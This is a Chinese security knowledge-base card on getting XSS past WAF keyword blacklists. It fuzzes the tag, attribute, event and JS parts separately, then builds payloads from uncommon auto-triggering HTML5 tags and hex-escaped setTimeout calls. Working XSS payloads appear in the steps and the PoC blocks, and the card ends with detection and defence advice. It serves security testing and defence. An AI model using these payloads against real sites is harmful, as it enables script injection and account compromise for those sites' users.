---
id: web-generic-xss-waf-component-fuzz-uncommon-tags-js-escape
title: XSS WAF 绕过：按标签/属性/事件/JS 四段拆分 fuzz 找放行集合，用不常见 HTML5 标签事件与 setTimeout 十六进制转义构造 payload
type: scenario
domain: web
path: web/generic/xss
technique: xss-waf-component-fuzz-uncommon-tags-js-escape
tags:
- xss
- waf-bypass
- fuzz
- html5
- event-handler
- js-obfuscation
- blacklist
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1250
  verified_at: '2026-12-14T13:18:48+08:00'
  notes: 已对照原文 13 张截图核对四段拆分 fuzz 方法、details/button/select/keygen/textarea 标签与 svg 事件放行结果、setTimeout 十六进制转义+反引号 payload；与冷门事件卡为不同绕过思路，并列保留
url: /docs/web/generic/xss/web-generic-xss-waf-component-fuzz-uncommon-tags-js-escape/
draft: false
kb_aliases:
- XSS 分段 fuzz
- '[TAG][EVENT] 字典爆破'
- 不常见标签 XSS
- 事件属性 fuzz 绕过
- setTimeout 十六进制转义 XSS
---

## 一句话结论

当 WAF 用正则/黑名单匹配整段 XSS 特征时，把 payload 拆成 `[TAG]`、`[ATTR]`、`[EVENT]`、`[SAVE_PAYLOAD]` 四段分别 fuzz，找出每段不被拦截的取值集合再组合：优先使用黑名单未覆盖的不常见 HTML5 标签与事件（details/ontoggle、button/select/keygen/textarea + autofocus/onfocus、svg 的 onkeydown 等），JS 段被拦时用 `setTimeout` 字符串参数 + 十六进制转义 + 反引号模板字面量拆散 `alert(`/引号/括号，即可在只做字符串匹配的 WAF 下执行。

## 原理

- **WAF 匹配的是特征串，浏览器解析的是语法**：黑名单通常覆盖 `<script>`、`<img onerror>`、`<svg onload>`、`alert(` 等常见形态；只要换用不在规则里的标签/事件/等价 JS 写法，整段 payload 就不命中规则，而浏览器仍按 HTML/JS 语义执行。
- **四段拆分 fuzz**：一个事件型 payload 可抽象为 `<[TAG] [ATTR]=Something [EVENT]=[SAVE_PAYLOAD] />`。固定其中三段、遍历另一段的字典（标签名、事件名、JS 表达式），以响应状态码/是否拦截为信号，分别收集放行的标签集、事件集与 JS 字符/函数集。
- **不常见标签/事件**：HTML5 新标签与新事件往往滞后进入 WAF 规则库。文章验证可用的包括 `<details open ontoggle=prompt(1)>`、`<button onfocus=prompt(1) autofocus>`、`<select autofocus onfocus=prompt(1)>`、`<keygen autofocus onfocus=...>`、`<textarea autofocus onfocus=...>`；事件段 fuzz 还得到 `<svg onkeydown=prompt(1) />`、`onkeyup`、`onmessage`、`onhashchange` 等放行项。
- **autofocus/ontoggle 自动触发**：`autofocus` 让元素加载后自动聚焦并触发 `onfocus`；`<details open ontoggle=...>` 在展开状态变化时自动触发，均不需要用户交互（keygen/textarea 等标签在对应浏览器中可聚焦）。
- **JS 段变形**：`setTimeout` 的第一个参数可以是字符串，字符串在定时器触发时被当代码求值。把 `alert(1)` 写成 `al\x65rt\x28/2/\x29`（`\x65`=e、`\x28`=(、`\x29`=)），再用反引号模板字面量包裹整个字符串（`setTimeout`al\x65rt\x28/2/\x29``），即可避开对 `alert`、引号、括号的字面匹配；配合 `onkeyup`/`onkeydown` 在用户按键时触发。
- **成立边界**：反射/存储点未做 HTML 实体编码或 CSP 拦截；WAF 只做字符串/正则匹配，未解析 HTML/JS 语义；目标浏览器支持所用标签/事件。

## 触发条件

- 存在可控的 HTML 输出点（反射或存储型 XSS），WAF 对请求/响应做关键词黑名单。
- WAF 规则未覆盖不常见标签/事件或等价 JS 写法。
- 受害者使用支持相应 HTML5 标签/事件的浏览器；需要交互的 payload 需诱导按键等操作。

## 利用步骤

1. 先发基础 payload（如 `<script>alert(1)</script>`）确认被拦，再 fuzz 一批标签名，记录未被拦的标签。
2. 按 `<[TAG] [ATTR]=Something [EVENT]=[SAVE_PAYLOAD] />` 模板，用 Burp Intruder 或 XSS Fuzzer 固定三段、逐段替换字典，收集放行的标签、事件、JS 片段。
3. 优先组合自动触发标签：`<details open ontoggle=prompt(1)>`、`<button onfocus=prompt(1) autofocus>`、`<select autofocus onfocus=prompt(1)>`、`<keygen autofocus onfocus=prompt(1)>`、`<textarea autofocus onfocus=prompt(1)>`。
4. 事件段用 fuzz 结果替换：如 `<svg onkeydown=prompt(1) />`、`onkeyup` 等。
5. JS 段被拦时改用 `setTimeout` 字符串 + 十六进制转义 + 反引号，如 `<video onkeyup=setTimeout`al\x65rt\x28/2/\x29``>`，在浏览器中按键验证执行。

## PoC

```html
<details open ontoggle=prompt(1)>
<button onfocus=prompt(1) autofocus>
<select autofocus onfocus=prompt(1)>
<keygen autofocus onfocus=prompt(1)>
<textarea autofocus onfocus=prompt(1)>
<svg onkeydown=prompt(1) />
```

```html
<video onkeyup=setTimeout`al\x65rt\x28/2/\x29``>
<video onkeydown=setTimeout`al\x65rt\x28/1/\x29``>
```

## 变体与关联

- 任意可聚焦元素的 `autofocus` + `onfocus` 自动触发变体（tabindex/contenteditable 等）已有独立场景卡。
- HTML 标签语法位置的填充符（空白/控制字符/`/`）fuzz 可进一步打散 `on\w+=` 等特征，与本卡的四段拆分互补。
- 双写、大小写、HTML 实体编码等字符串层绕过可替换 JS 段的变形方式。
- 若部署 CSP，需结合 CSP 绕过（JSONP、nonce 复用、unsafe-eval 等）。

## 检测与防御

- 检测：审计输出点是否做上下文编码；WAF 日志关注非常见标签/事件名、`setTimeout` 字符串参数、`\x` 转义与反引号组合。
- 防御：输出编码（HTML/属性/JS 上下文）优先于黑名单；使用 CSP 禁止内联事件与 eval；WAF 规则应基于 HTML/JS 解析而非纯正则，并及时更新 HTML5 标签/事件覆盖；对事件属性做白名单。
